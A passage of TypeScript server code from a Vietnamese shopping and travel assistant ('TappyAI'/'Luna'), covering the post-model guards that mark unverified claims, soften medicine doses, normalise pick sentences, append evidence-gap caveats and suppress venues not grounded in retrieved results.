    // after it — except a medicine DOSE: that figure goes, the medicine and the advice stay, and the sentence points to the label / a pharmacist.
    const afterGate = v4Shadow
      ? (() => {
        const cut = !!gate && gate.removedSentences > 0
        const base = cut ? qual('no_fabrication', unsupported.text, gate!.text) : gate ? gate.text : unsupported.text
        const fabricated = (gate?.claims ?? []).filter(c => c.state === 'FABRICATED')
        const marked = cut ? markUnverifiedClaims(base, fabricated.filter(c => c.category !== 'dosage').map(c => c.value), lang, { sentenceEnd: collector?.retrievalV5 === true }) : { text: base, marked: 0 }
        const soft = softenDoseClaims(marked.text, fabricated.filter(c => c.category === 'dosage').map(c => c.value), lang)
        if (marked.marked || soft.softened) { console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'claim_marks_v4', marked: marked.marked, doses_softened: soft.softened })); gt('claim_marks_v4', base, soft.text) }
        return soft.text
      })()
      : gate ? gate.text : unsupported.text
    const entityGuard = collector?.semanticRanking && gateCorpus.length > 0
      ? groundEntityNames(afterGate, { corpus: gateEvidenceCorpus, userTexts: collector.userTexts ?? [userText] }, lang, { skipAmounts: collector.consultative === true, labelFromText: collector.consultative === true, strictModelNames: lunaOne, ...(collector.consultV3 === true ? { orderFree: true, dropUnsupported: true } : {}) })
      : null
    if (entityGuard && entityGuard.ungrounded.length) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'entity_name', checked: entityGuard.checked, ungrounded: entityGuard.ungrounded.length }))
    if (entityGuard) gt('entity_name', afterGate, entityGuard.text)
    // TAPPY_ANSWER_V4: the entity-name check is a quality stage — shadow (its V3 `dropUnsupported` deletes the sentence of an unseen name).
    if (entityGuard) entityGuard.text = qual('entity_name', afterGate, entityGuard.text)
    const evRestored = evShield.restore(entityGuard ? entityGuard.text : afterGate)
    if (collector?.evidenceTrace && evShield.report.sentences) { try { collector.evidenceTrace({ ...evShield.report }) } catch { /* trace only */ } }
    // CONSULT_V3 (owner 17/10, UAT đợt A): the "30.000.000đ ÷ 2 người = …" line is not added — the budget table below already allocates the
    // user's total (it stood next to the table as a duplicate). Off the flag: unchanged.
    // CONSULT_ONE_BRAIN: the same (localhost 29/10: "💰 Ngân sách: 15.000.000đ ÷ 2 người = 7.500.000đ/người · ÷ 3 ngày…" was appended after the model's own split of the 15 triệu).
    const budgeted0 = collector?.consultV3 === true || collector?.oneBrain === true ? planMask.restore(evRestored) : appendPlanBudgetMath(planMask.restore(evRestored), collector?.userTexts ?? [userText], lang).text
    // The user's own trip total (nearest statement wins; a figure under 500.000đ is a slang misread, not a trip budget) — CONSULT_V3 allocates it.
    const v3UserTotal = collector?.consultV3 === true
      ? ((collector.userTexts ?? [userText]).slice().reverse().map(t => extractPlanTotalBudget(t)).find(v => v !== null && v >= 500_000) ?? null)
      : null
    // CONSULTATIVE_IN_AGENT: the model's `budget_lines` (unit prices) become the labelled whole-party budget, computed here (planBudget.ts).
    const budgeted = collector?.consultative === true && budgeted0.includes('[TAPPY_PLAN]')
      ? appendPlanBudget(budgeted0, [
        ...[...planPriceEvidenceFromRows(latestPlaces as Record<string, unknown>[], snippetPricesByEntity).values()].flat(),
        ...gateEvidenceCorpus.flatMap(vndAmountsIn),
      ], vnToday(), lang, { allowEstimates: collector?.consultV3 === true, userTotal: v3UserTotal }).text
      : budgeted0
    // Consult V2: the server's buttons replace whatever [FOLLOWUPS] the model wrote (web reads the FIRST block).
    // The "còn N lựa chọn" line is COUNTED here, not left to the model (replay 2026-09-29: the model
    // dropped it on every pick): N = candidates the search returned − the ones this reply names.
    // The pick sentence in the approved "**Mình chọn: X**" form (normalised by code; the model often
    // writes "Mình gợi ý **X**" — replay 2026-09-29).
    gt('evidence_restore', unsupported.text, evRestored)
    gt('plan_budget_math', planMask.restore(evRestored), budgeted)
    const consultPickTurn = ['pick', 'more', 'reject', 'compare'].includes(collector?.consultTurn ?? '')
    // Candidates = the card set (placesRecommendations — presearch rows reach it; latestPlaces does not,
    // because presearch frames are prefixed outside this filter), then the model's own rows, then products.
    const consultCandidates = collector?.placesRecommendations?.length
      ? collector.placesRecommendations.map(r => r.entity.identity.name)
      : latestPlaces.length ? latestPlaces.map(p => p.name ?? '') : productRecords.length ? productRecords.map(r => r.title || '') : shoppingMarkerNames(collector?.shoppingMarker)
    // A place reply with no pick sentence (replay FOOD-1 "more": "gợi ý thêm 3 quán: **A** … **B** …"):
    // the card's recommended row when the reply names it, else the first candidate the reply bolds.
    const placePickFallback = (() => {
      if (!consultPickTurn || collector?.shoppingMarker) return null
      const bolds = [...budgeted.matchAll(/\*\*([^*\n]{3,120})\*\*/g)].map(m => m[1].trim().toLowerCase())
      const named = (n: string) => { const f = n.trim().toLowerCase(); return f.length >= 3 && bolds.some(b => f.includes(b) || b.includes(f)) }
      const rec = collector?.placesRecommendations?.find(r => r.recommended)?.entity.identity.name
      if (rec && named(rec)) return rec
      const fromCards = (collector?.placesRecommendations ?? []).map(r => r.entity.identity.name).find(named)
      if (fromCards) return fromCards
      // A compare with no card (replay FOOD-1 "A hay B?" → "…**Unatoto** là lựa chọn an toàn hơn… Bạn định
      // chọn quán nào?"): the compared venue the reply bolds FIRST is the one it leads with.
      const refers = collector?.consultRefers ?? []
      for (const b of bolds) {
        const hit = refers.find(r => { const f = r.trim().toLowerCase(); return f.length >= 3 && (f.includes(b) || b.includes(f)) && b.length >= 3 })
        if (hit) return hit
      }
      // No bold at all (replay SPA-3 "…ME IN NAIL là lựa chọn chắc chắn hơn"): the compared venue named in a
      // sentence that says it is the better one; or the only compared venue the reply names.
      if (collector?.consultTurn === 'compare' && refers.length) {
        const low = budgeted.toLowerCase()
        const sentences = low.split(/(?<=[.!?\n])\s+/)
        const better = /(?:chắc chắn hơn|tốt hơn|hợp hơn|phù hợp hơn|đáng chọn hơn|nên chọn|an toàn hơn|lựa chọn (?:tốt|chắc|an toàn)|ổn hơn)/
        const inBetter = refers.filter(r => sentences.some(s => better.test(s) && s.includes(r.trim().toLowerCase())))
        if (inBetter.length === 1) return inBetter[0]
        const mentioned = refers.filter(r => low.includes(r.trim().toLowerCase()))
        if (mentioned.length === 1) return mentioned[0]
      }
      // An event reply (R11) lists Ticketbox events as links and states no pick: the FIRST event it lists.
      const firstEvent = /\[([^\]\n]{3,120})\]\(https?:\/\/(?:www\.)?ticketbox\.vn\/[^)\s]+\)/.exec(budgeted)
      if (firstEvent) return firstEvent[1].replace(/\*+/g, '').trim()
      return null
    })()
    // Reason labels are not alternatives (replay ENT-1: "- **Yên tĩnh hơn**: …" read as 3 alternatives): on a
    // consult pick turn a bolded list label that is no candidate's name loses its bold.
    const candidateKeys = [...consultCandidates, ...(collector?.consultRefers ?? [])].map(n => n.trim().toLowerCase()).filter(n => n.length >= 3)
    const unlabelled = consultPickTurn
      ? budgeted.replace(/^(\s*(?:[-•*]|\d+[.)])\s+)\*\*([^*\n]{2,40})\*\*(\s*:)/gm, (m, lead: string, label: string, colon: string) => {
        const l = label.trim().toLowerCase()
        return candidateKeys.some(k => k.includes(l) || l.includes(k)) ? m : `${lead}${label}${colon}`
      })
      : budgeted
    // A COMPARE answers "A hay B?" — the pick sentence is never supplied from a card (UAT §10 SHOP-2 t4, 30/09, level B:
    // the compare searched again and the code wrote "Mình chọn: <a third product from the new card>").
    const cardPickFallback = collector?.consultTurn === 'compare' ? null : (shoppingPickName(collector?.shoppingMarker) ?? placePickFallback)
    // PHIÊN LUNA: on a reject turn the server never re-offers a name already shown as its fallback pick (replay 30/09
    // SHOP-1 t6: "không thích màu đen" → the card's recommendation was the black case already shown → a B).
    const foldName = (n: string) => n.normalize('NFC').toLowerCase().replace(/\s+/g, ' ').trim()
    // Luna more/reject: an honest "nothing new fits" is kept — the server does not write a pick Luna declined (replay
    // 30/09 SHOP-3 t6: fallback inserted "Mình chọn: Dell XPS 13 Cũ" after Luna declined it because the user wants new).
    // PHIÊN LUNA: the pick line is written only for the option Luna's own text leads with ("**X** là lựa chọn mình nghiêng
    // về…" = Luna's pick, phrased differently — replay 30/09 final none: without it the pick vanished and every "chỗ đó"
    // after it lost its referent). An option Luna names only to set aside ("mình không chọn … vì bạn muốn máy mới") or
    // does not name at all is a decline, and stays one.
    const lunaLeadsWith = (name: string | null): boolean => {
      if (!name) return false
      const t = foldName(unlabelled), n = foldName(name).slice(0, 24)
      const at = t.indexOf(n)
      if (at < 0) return false
      const sentence = t.slice(Math.max(0, t.lastIndexOf('.', at) + 1), (t.indexOf('.', at + n.length) + 1) || undefined)
      const firstBold = /\*\*([^*\n]{2,160})\*\*/.exec(unlabelled)?.[1]
      return !/không (?:chọn|ưu tiên|phải lựa chọn chính)|loại|chưa khớp/.test(sentence) && !!firstBold && foldName(firstBold).startsWith(n.slice(0, 12))
    }
    const lunaDeclinable = consultLunaEnabled() && !lunaLeadsWith(cardPickFallback)
    const fallbackShown = lunaDeclinable || !!cardPickFallback && consultLunaEnabled() && collector?.consultTurn === 'reject'
      && (collector?.consultShown ?? []).some(n => { const a = foldName(n), b = foldName(cardPickFallback); return a.length >= 4 && (a.includes(b) || b.includes(a)) })
    const pickNormalized0 = consultPickTurn ? normalizePickSentence(unlabelled, fallbackShown ? null : cardPickFallback) : unlabelled
    // Phase 3C / D7: with the Brief on, the pick sentence names the ENGINE Pick; a different name written by the model is rewritten and logged.
    const enginePickEnforced = collector?.consultBrief === true && consultPickTurn && pickName ? enforceEnginePickSentence(pickNormalized0, pickName) : null
    if (enginePickEnforced?.diverged) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'engine_pick_authoritative', step: 'pick_sentence_rewritten', engine_pick: pickName, model_pick: enginePickEnforced.diverged }))
    const pickNormalized = enginePickEnforced ? enginePickEnforced.text : pickNormalized0
    // Owner 29/09 "hạn chế guard vá": every post-model text patch on a consult turn is COUNTED (logged once per
    // turn below), so a patch that fires often is replaced by a prompt/structure fix instead of piling up.
    const consultPatches: string[] = []
    if (unlabelled !== budgeted) consultPatches.push('reason_labels')
    if (pickNormalized !== unlabelled) consultPatches.push(/\*\*Mình chọn:/.test(unlabelled) ? 'pick_sentence_form' : 'pick_sentence_added')
    const withRemaining = consultRemainingLineN(pickNormalized, footerRemaining(placesView), lang, { add: !!collector?.consultButtons?.length && !styleLuna6On() })
    const placeGuarded = collector?.consultButtons?.length
      ? `${withRemaining.replace(/\[FOLLOWUPS\][^\n]*?(?:\[\/FOLLOWUPS\]|\n|$)/gi, '').trimEnd()}\n\n[FOLLOWUPS]${collector.consultButtons.join('|')}[/FOLLOWUPS]`
      : withRemaining
    // G1 telemetry: what the place-claim guard removed and why. Counts only — never user
    // text, never a venue name. Console-only, like `tappyai_tool_called`; the UsageEvent
    // vocabulary is a privacy surface and is deliberately not extended here.
    if (placeGuardResult?.stats) {
      const st = placeGuardResult.stats
      console.log(JSON.stringify({
        type: 'tappyai_guard', guard: 'place_claim', v2: guardV2,
        sentences_in: st.sentences_in, sentences_removed: st.sentences_removed,
        chars_in: st.chars_in, chars_removed: Math.max(0, st.chars_in - st.chars_out), chars_kept: st.chars_out,
        reasons: st.reasons, unattributable_claims: st.unattributable_claims, attribution: st.attribution, samples: st.samples,
        pick_attributable: st.pick_attributable,
      }))
    }
    // Last point before the bytes leave the server: drop any provider tool-use
    // tags that leaked into the prose, so no client has to defend against them
    // (and so the end-anchored CTA fallback still matches).
    //
    // 🔑 BOTH guards run, in this order, and the order is the decision. The spec guard rewrites
    // prose and must therefore see prose; the scaffolding strip removes non-prose tags and must
    // be last, because anything that runs after it could reintroduce a tag. Taking either side of
    // this conflict alone would have silently dropped one of the two.
    /**
     * CLARIFICATION BACKSTOP. The decision frame told the model whether a
     * question was worth asking; measured 2026-09-15 the model still closed
     * with "bạn thích ăn gì?" on turns where the frame said recommend-or-say-so.
     * Reflex taste/type questions go under `no_reflex`; decision-critical ones
     * (where, when, how many, budget, which item) always stay; at most one
     * question survives either way. Prose only — machine blocks untouched.
     */
    // Answer first, ask after (owner 2026-09-28; c40 P2): a question BEFORE the answer on a searched
    // turn moves to the end (or goes, when the reply already ends asking).
    gt('pick_sentence', budgeted, placeGuarded)
    // CONSULTATIVE_IN_AGENT: these two are voice-shaping, not fact guards (they move or drop the model's own questions) — the model decides how to
    // ask, and askGate.ts is the only rule about WHEN. Off under the flag; unchanged (byte for byte) without it. See docs/phase8/POST-MODEL-FILTERS.md.
    if (collector?.consultative) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'filters_disabled_by_flag', filters: ['answer_first', 'clarification'] }))
    // P0-2 rest (30/10): on one brain the model's question stays where it wrote it, and a second "?" (a heading "### Nên ở khu nào?") is not deleted.
    const answeredFirst = (hadPlaceSearch || travelIntent) && !collector?.consultative && collector?.oneBrain !== true ? answerFirst(placeGuarded) : { text: placeGuarded, moved: null }
    if (answeredFirst.moved) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'answer_first', step: answeredFirst.moved }))
    // POST-UAT B7: on agent turns a requested information checklist ("mình cần biết:" + list) is one question unit.
    const clarifiedBase = collector?.consultative || collector?.oneBrain === true ? answeredFirst.text : guardClarifications(answeredFirst.text, collector?.clarificationPolicy ?? 'allow', { checklist: collector?.agentMode === true }).text
    /**
     * Consultative V1 (flag): three prose guards, in this order, on prose only.
     *   search-claim  — "mình đã kiểm tra / tìm lại" on a turn that ran no tool.
     *   atmosphere    — an adjective about a named venue that its fetched text
     *                   does not support (the pick sentence is counted, not cut).
     *   prose-shape   — no card re-listing, one alternative, ≤ 6 sentences.
     * With the flag OFF `collector.consultativeV1` is undefined and this is the
     * identity — the string is untouched, byte for byte.
     */
    // R7: the [TAPPY_PLAN] body stays masked through the V1 prose guards too — their line tidy dropped a JSON
    // line with more ")" than "(" as a "fragment", leaving an empty or headless plan block.
    gt('answer_first', placeGuarded, answeredFirst.text)
    gt('clarification', answeredFirst.text, clarifiedBase)
    const clarified = ((): string => {
      const v1PlanMask = maskPlanBody(clarifiedBase)
      return v1PlanMask.restore((() => {
      const v1 = collector?.consultativeV1
      // CONSULT_V3: the model's alternatives and wording are kept (the atmosphere cut turned a two-way answer into one pick, UAT 17/10).
      // P0-2 rest (30/10): one brain too - the V1 prose guards delete ("mình đã kiểm tra…" on a no-tool turn) and reshape (≤ 6 sentences).
      if (!v1 || collector?.consultV3 === true || collector?.oneBrain === true) return v1PlanMask.text
      const claims = guardSearchClaims(v1PlanMask.text, { madeToolCall: anyToolCalled || v1.namedRefetch.length > 0 })
      const v1Attrs = extractAttributes(placeEntityTexts)
      const gapAttributes = v1.hardGaps.map(g => attributeForHard(g as Hard)).filter((a): a is NonNullable<typeof a> => a !== null)
      // Wave 3 (W3, R3-03): the post-processing that turns a consult answer into "a short pick" steps aside only for an answer that REALLY has a structure (a markdown table, or two headings) AND only on a turn that
      // asked for one (the flag). A long simple pick keeps every guard it has always had.
      const structuredAnswer = collector?.structuredSynthesis === true && hasMarkdownStructure(claims.text)
      // (CONSULT_ONE_BRAIN never reaches this block since 30/10: the atmosphere cut measured 28/10 - a cafe reply shrunk to one line - is skipped with it.)
      const atmosphere = guardAtmosphereClaims(claims.text, { attrs: v1Attrs, names: snippetPlaceNames, gapAttributes, agentHedges: collector?.semanticRanking === true, ...(structuredAnswer ? { labelWords: new Set(foldWords((collector?.userTexts ?? [userText]).join(' '))) } : {}) })
      // The shape rules are about a card-backed decision. A turn with no venues (a film
      // recommendation, a subject question) keeps its prose — measured E7: the cap dropped
      // films two and three as "least informative".
      const hasVenues = snippetPlaceNames.length > 0 || v1.carried.length > 0
      // Consult V2: a detailed plan is not reshaped into a 3-6 sentence pick (it cut 17 → 6 sentences in
      // replay); a pick keeps up to 2 alternatives (owner-approved frame). Claim guards are unchanged.
      const consultPlan = collector?.consultTurn === 'plan'
      // The Agent writes its own answer (it decides to answer, ask or call a tool): the legacy "pick + why + one alternative, ≤ 6 sentences"
      // shape is NOT applied to it. UAT 2026-10-07: a 10-sentence recipe after a place turn was cut to 6 (capped 4, 3 orphan lines) because
      // the previous turn's venues counted as `carried`. The claim guards below (search claims, atmosphere, budget-fit, evidence gaps)
      // still run on Agent prose.
      const agentOwnsProse = collector?.agentMode === true
      const shape = !hasVenues || consultPlan || agentOwnsProse || structuredAnswer ? { text: atmosphere.text, stats: { sentences_in: 0, sentences_out: 0, listing_removed: 0, alternatives_removed: 0, capped: 0 } } : guardProseShape(atmosphere.text, {
        rendersCard: v1.rendersCard,
        // CONSULT_UNWIND_S3C: 3 alternatives (HEAD 2); CONSULT_UNWIND_S3B: a fuller answer is not cut back to the short pick (20 sentences, HEAD 9 / 13).
        ...(collector?.consultTurn ? { maxAlternatives: consultUnwindS3cOn() ? UNWIND_PICK_ALTERNATIVES : 2, maxSentences: consultUnwindS3bOn() ? UNWIND_MAX_SENTENCES : adviceEnabled() ? 13 : 9 } : {}),
        venues: snippetPlaceNames.map(name => ({
          name,
          rating: ratingsByEntity.get(name)?.[0] ?? null,
          reviewCount: reviewCountsByEntity.get(name)?.[0] ?? null,
          hours: hoursByEntity.get(name) ?? null,
          address: addressesByEntity.get(name) ?? null,
          phone: phonesByEntity.get(name)?.[0] ?? null,
        })),
      })
      // A line the guards left with no letters or digits — a stranded emoji, a
      // lone dash — is not a sentence (measured F3: " 🍷" on its own line).
      // A line that is nothing but a markdown link ("[website của quán](…).") goes too when the
      // card renders — the card carries the links, the layout rule keeps them out of the prose.
      const machineLine = (l: string) => /^\s*\[(?:CTA_BUTTONS|FOLLOWUPS|TAPPY_PLAN|TAPPY_SHOPPING|TAPPY_PLACES|\/)/.test(l)
      const linkOnlyLine = (l: string) => v1.rendersCard && /^\s*\[[^\]]+\]\([^)]+\)[\s.!,;:]*$/.test(l)
      // A FRAGMENT an earlier guard left behind — a line with more ")" than "(" ("Lau nhà, thời
      // gian chạy) để chọn…", measured S4), or one that opens lowercase mid-word after a paragraph
      // break — is not a sentence either. Machine lines and list items are never judged.
      const fragmentLine = (l: string) => {
        if (machineLine(l)) return false
        // A list marker with nothing after it ("1.", "2.3." — the items were cut by an earlier
        // guard, measured F6) is a fragment; a real list item is not judged.
        if (/^\s*(?:\d+[.)]\s*)+$/.test(l) || /^\s*[-*•]\s*$/.test(l)) return true
        if (/^\s*(?:[-*•]|\d+[.)])\s/.test(l)) return false
        const open = (l.match(/\(/g) ?? []).length
        const close = (l.match(/\)/g) ?? []).length
        if (close > open) return true
        // (measured Android F4: a 16-word tail "liên hệ trực tiếp qua số điện thoại …" left by a clause cut)
        return /^\s*\p{Ll}/u.test(l) && /[.!?…]\s*$/.test(l) && l.trim().split(/\s+/).length <= 24
      }
      // The line tidy exists to clean what the shape guard left behind; Agent prose was not shaped, so it is not "tidied" (it would drop
      // a recipe line that merely starts in lower case).
      // Wave 3 (W3): a markdown table row ("| a | b |", its "|---|---|" rule included) is structure, not a stranded fragment: a structured answer keeps its tables whole.
      // CONSULT_UNWIND_S3B asks for a table when options are compared; measured on localhost 28/10 (L2, a 3-bank rate comparison): the "|---|---|" rule has no letter or
      // digit, so this tidy dropped it and the table reached the user as raw "|" lines. With S3B a table row is kept whole on every consult turn, as W3 keeps it.
      const tableRow = (l: string) => (structuredAnswer || consultUnwindS3bOn()) && /^\s*\|.*\|\s*$/.test(l)
      const tidy = agentOwnsProse ? shape.text : shape.text.split('\n')
        .filter(l => l.trim() === '' || machineLine(l) || tableRow(l) || (/[\p{L}\p{N}]/u.test(l) && !linkOnlyLine(l) && !fragmentLine(l)))
        .join('\n').replace(/\n{3,}/g, '\n\n')
      /**
       * The evidence gap, said out loud. The prompt asks the model to name a
       * stated constraint it found no evidence for; measured 2026-09-18 (F3,
       * F4) it did not. So the sentence is appended here, from the frame and
       * the row set, exactly like the G1b fallback: server-authored, placed
       * before the machine blocks, never a claim about the venue.
       */
      // One word list for every constraint (hardConstraints.ts) — a gap the route computed can no
      // longer be invisible here (this list used to know 7 of the 12 and filtered the rest away).
      // B1: the product unit's gaps (size, variant, stock, recipient, unknown type) have their own words.
      const gapWords: Record<string, [string, string]> = { ...HARD_GAP_WORDS, ...SHOPPING_GAP_WORDS }
      /**
       * A budget-FIT claim with no price on any row — "Cả hai quán đều dưới 80k/bát", "hoàn
       * toàn vừa tầm", "trong tầm giá" (measured F2) — is a guess dressed as a fact. The money
       * guard lets it through because the amount echoes the user's own number; here, with the
       * budget gap known, the sentence goes (never the pick sentence — the price line below says
       * the honest thing once).
       */
      const fitClaim = /\b(?:deu |hoan toan |chac chan |van )?(?:duoi|trong tam(?: gia)?|vua tam|nam trong|hop (?:tui tien|ngan sach)|vua (?:voi )?ngan sach|dung ngan sach|khong vuot|re hon ngan sach|within (?:your )?budget|under your budget)\b/
      // (CONSULT_ONE_BRAIN never reaches this block since 30/10: the budget-fit cut that removed "Giá đang niêm yết 2.090.000₫, dưới ngân sách 3 triệu" on 29/10 is skipped with it.)
      const tidyBudget = !v1.budgetGap ? tidy : (() => {
        const protB = protectedSpans(tidy)
        const spansB = sentenceSpans(tidy)
        let seenPick = false
        let removed = 0
        const kept = spansB.map(([a, b]) => {
          const s = tidy.slice(a, b)
          if (protB.some(([pa, pb]) => pa === a && pb === b) || !s.trim()) return s
          const f = normalizeVN(s.toLowerCase())
          const namesVenue = snippetPlaceNames.some(n => n && f.includes(normalizeVN(n.toLowerCase())))
          if (!seenPick && namesVenue) { seenPick = true; return s }
          if (fitClaim.test(f) && /\d/.test(f) && !/chua|khong (?:co|thay)|not/.test(f)) { removed++; return '' }
          return s
        }).join('')
        return removed === 0 ? tidy : kept.replace(/[ \t]+\n/g, '\n').replace(/\n{3,}/g, '\n\n').trim()
      })()
      const said = normalizeVN(tidyBudget.toLowerCase())
      // "Said" means the gap was ACKNOWLEDGED, not that the word appears — measured F3, the pick
      // sentence claimed "yên tĩnh" with no evidence, which is the opposite of naming the gap.
      const acknowledged = /chua (?:thay|co|tim thay) (?:duoc )?bang chung|khong (?:tim )?thay bang chung|chua xac nhan duoc|no evidence|could not (?:find|confirm)/.test(said)
      const unsaid = acknowledged ? [] : v1.hardGaps.filter(g => gapWords[g])
      // A gap with no words is a table hole, never a silent skip.
      for (const g of v1.hardGaps) if (!gapWords[g]) console.warn(JSON.stringify({ type: 'tappyai_consultative_v1', step: 'gap_without_words', hard: g }))
      const contraryUnsaid = (v1.hardContrary ?? []).filter(g => gapWords[g] && !/khong (?:co|thay)|kem|lacks?|no (?:ac|air)/.test(said))
      const budgetUnsaid = v1.budgetGap && !/chua (?:co|thay|tim thay) (?:duoc )?(?:muc |thong tin )?gia|khong (?:co|tim thay) (?:muc |thong tin )?gia|no price/.test(said)
      const headsUp: string[] = []
      // M7 (TAPPY_AGENT=2): Luna owns reading the user's needs and what to caution about. These lines come from the legacy situation
      // frame, which parses the conversation itself and knows nothing of the task state — measured SR-G1: the user dropped "yên tĩnh" for
      // "gần biển" and code still appended "chưa thấy bằng chứng về yên tĩnh". Facts stay protected by the guards; Phase 7 / legacy unchanged.
      // (CONSULT_ONE_BRAIN never reaches this block since 30/10, so the appended caution measured 28/10 on a scooter comparison cannot come back.)
      const runtimeOwnsCautions = collector?.semanticRanking === true
      if (unsaid.length > 0 && !runtimeOwnsCautions) {
        // B1: a shopping turn's heads-up points at the seller page, not at a phone call.
        const shoppingGaps = unsaid.every(g => g in SHOPPING_GAP_WORDS)
        headsUp.push(lang === 'en'
          ? (shoppingGaps
            ? `I could not confirm ${unsaid.map(g => gapWords[g][1]).join(', ')} from the listings — check the seller page before ordering.`
            : `I found no evidence about ${unsaid.map(g => gapWords[g][1]).join(', ')} for these places — worth a call before you go.`)
          : (shoppingGaps
            ? `Mình chưa xác nhận được ${unsaid.map(g => gapWords[g][0]).join(', ')} từ các listing — bạn kiểm tra trên trang bán trước khi đặt.`
            : `Mình chưa thấy bằng chứng về ${unsaid.map(g => gapWords[g][0]).join(', ')} ở các quán này — nên gọi hỏi trước khi đi.`))
      }
      if (contraryUnsaid.length > 0 && !runtimeOwnsCautions) {
        headsUp.push(lang === 'en'
          ? `Some reviews say ${contraryUnsaid.map(g => gapWords[g][1]).join(', ')} is lacking here — worth checking before you go.`
          : `Có đánh giá nói ${contraryUnsaid.map(g => gapWords[g][0]).join(', ')} ở đây không tốt — nên hỏi trước khi đi.`)
      }
      if (budgetUnsaid && !runtimeOwnsCautions) {
        headsUp.push(lang === 'en'
          ? 'None of these results carries a price, so I cannot confirm they fit your budget.'
          : 'Kết quả chưa có mức giá, nên mình chưa khẳng định được có vừa ngân sách của bạn không.')
      }
      const withHeadsUpRaw = headsUp.length === 0 ? tidyBudget : (() => {
        const at = earliestMarker(tidyBudget)
        const head = tidyBudget.slice(0, at).replace(/\s+$/, '')
        const tail = tidyBudget.slice(at)
        return `${head}${head ? '\n\n' : ''}${headsUp.join(' ')}${tail ? `\n\n${tail}` : ''}`
      })()
      // At most two hedges; beyond that they are merged into one sentence (hedgeCap.ts).
      // WS2 (TAPPY_AGENT=2): Luna's own hedges are its answer — not merged into one code-written sentence. Measured WS-L1: the merge
      // removed 156 characters of Luna's reply (a hotel name, its honest budget caveat) and wrote "chưa xác nhận được dữ liệu xác nhận và …".
      // Wave 3 (W3): a structured answer says "chưa xác minh" in each table cell and in its own section on purpose: merging those into one sentence would undo the table.
      const hedged = runtimeOwnsCautions || structuredAnswer ? { text: withHeadsUpRaw, hedges: 0, merged: 0, unmergeable: 0 } : capHedges(withHeadsUpRaw, { lang, pickNames: snippetPlaceNames })
      const withHeadsUp = hedged.text
      console.log(JSON.stringify({
        type: 'tappyai_guard', guard: 'consultative_v1',
        search_claims_removed: claims.removed, any_tool_called: anyToolCalled,
        atmosphere_removed: atmosphere.removed, atmosphere_unsupported_in_pick: atmosphere.unsupportedInPick,
        ...shape.stats, orphan_lines_removed: shape.text.split('\n').length - tidy.split('\n').length,
        heads_up: headsUp.length, gaps_unsaid: unsaid, contrary_unsaid: contraryUnsaid, budget_unsaid: budgetUnsaid,
        hedges: hedged.hedges, hedges_merged: hedged.merged, hedges_unmergeable: hedged.unmergeable,
        carried: collector?.consultativeV1?.carried.length ?? 0,
      }))
      return withHeadsUp
    })())
    })()
    // A model link whose label names a registry merchant but whose URL is another site is unmade
    // here, at the same last point (live UAT 14 Sep 2026: "[Điện Máy Xanh](dienmaycholon.vn)").
    const systemPlaced = new Set<string>(systemLinkUrls)
    for (const p of places) for (const l of [...(p.order_links ?? []), ...(p.platform_links ?? [])]) systemPlaced.add(l.url)
    // The model's own [CTA_BUTTONS] block is validated HERE for every client (cross-platform CCP,
    // 14 Sep 2026): another registry merchant's button under a named-merchant request, a merchant
    // front door, a mislabelled destination — dropped; a promise on a results page — relabelled.
    // A false "chưa kết nối với <named provider>" claim is removed here too (the provider is in the
    // registry, so the claim is provably wrong — live UAT 15 Sep 2026, a Trip.com hotel turn).
    // …and any markdown link the model wrapped in bold/italic is un-emphasised, so Android's
    // single-pass renderer (which does not recurse into `**…**`) still linkifies the handoff.
    const scaffoldStripped = dropTruncatedTrailingBlock(unemphasizeLinks(stripFalseDisconnectClaims(validateModelCtaBlock(unlinkMislabelledMerchantLinks(stripModelScaffolding(clarified), systemPlaced, requestedProviderId), actionTranslator(lang), requestedProviderId), requestedProviderId)))
    /**
     * 🚨 THE GROUNDING GATE. Detection existed already; this is where it becomes
     * enforcement. Applied HERE, before the TikTok fold and before `finalText`
     * is composed, so every downstream consumer — the detectors, `presentedNames`,
     * `presentedIds`, and the bytes the user receives — sees the same gated text.
     *
     * Safe to run this late because place-list prose is BUFFERED: `flushedText`
     * is only released while `!placeToolSeen`, so nothing naming a venue has
     * been streamed yet and there is nothing to retract.
     */
    gt('consultative_v1', clarifiedBase, clarified)
    gt('scaffold_links_cta', clarified, scaffoldStripped)
    const gatedRaw = suppressUngroundedVenues(
      scaffoldStripped,
      [
        ...places.map(p => p.name || ''),
        ...productRecords.map(r => r.title || ''),
        ...(seed?.heldCandidates ?? []).map(c => c.name),
        // Phase 8 M4: a venue a page read this turn names is retrieved, not invented.
        ...pageGroundedNames(scaffoldStripped, collector?.guardEvidence),
      ],
      lang,
      // The turn's retrieval verdict. Without it the gate cannot tell "nothing to check
      // against because nothing was retrieved" from "nothing to check against because this
      // is a recall turn" — and it stood down for both.
      {
        placeSearch: placeSearchStatus,
        cardRenders: collector ? !!(collector.placesRecommendations?.length || collector.shoppingMarker) : undefined,
        // CONSULTATIVE_IN_AGENT: a plan answered in text has no card at all (planTurn clears the standalone cards), so no line may point at one.
        ...(collector?.planTurn && !scaffoldStripped.includes('[TAPPY_PLAN]') ? { noCardLine: true } : {}),
        ...(collector?.consultative ? { dayHeadings: true } : {}),
        // CONSULT_ONE_BRAIN: the model writes a place's name in its own order ("Bún chả Bà Thành" for the row "Bà Thành - Bún chả & Bún Hải Sản", measured 29/10)
        ...(collector?.consultV3 === true || collector?.oneBrain === true ? { pickAndOrderFree: true } : {}),
        // RETRIEVAL_V5 lần 2c (B3): label an unverified venue once, never cut its sentence
        // CONSULT_ONE_BRAIN: the same (measured 29/10, a venue the model read on a page: its name and address went and "Mở 06:30–14:00…" stood alone)
        ...(collector?.retrievalV5 === true || collector?.oneBrain === true ? { labelUngrounded: true } : {}),
      },
    )
    // Phase 7: the guards above may have removed the sentence an injected photo/link block was
    // placed under. A block with no owner named beside it goes too — never an image without its
    // name (see `dropOrphanedEnrichment`). Only when the injector ran on this reply.
    const orphans = cardOwnsEnrichment ? { text: gatedRaw.text, dropped: 0 } : dropOrphanedEnrichment(places, gatedRaw.text)
    if (orphans.dropped > 0) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'orphaned_enrichment', dropped: orphans.dropped }))
    const gated = { ...gatedRaw, text: orphans.text }
    gt('grounding_gate', scaffoldStripped, gatedRaw.text)
    gt('orphaned_enrichment', gatedRaw.text, orphans.text)
    // AUDIT ONLY (env-gated, never in production): what the grounding gate cut and against which
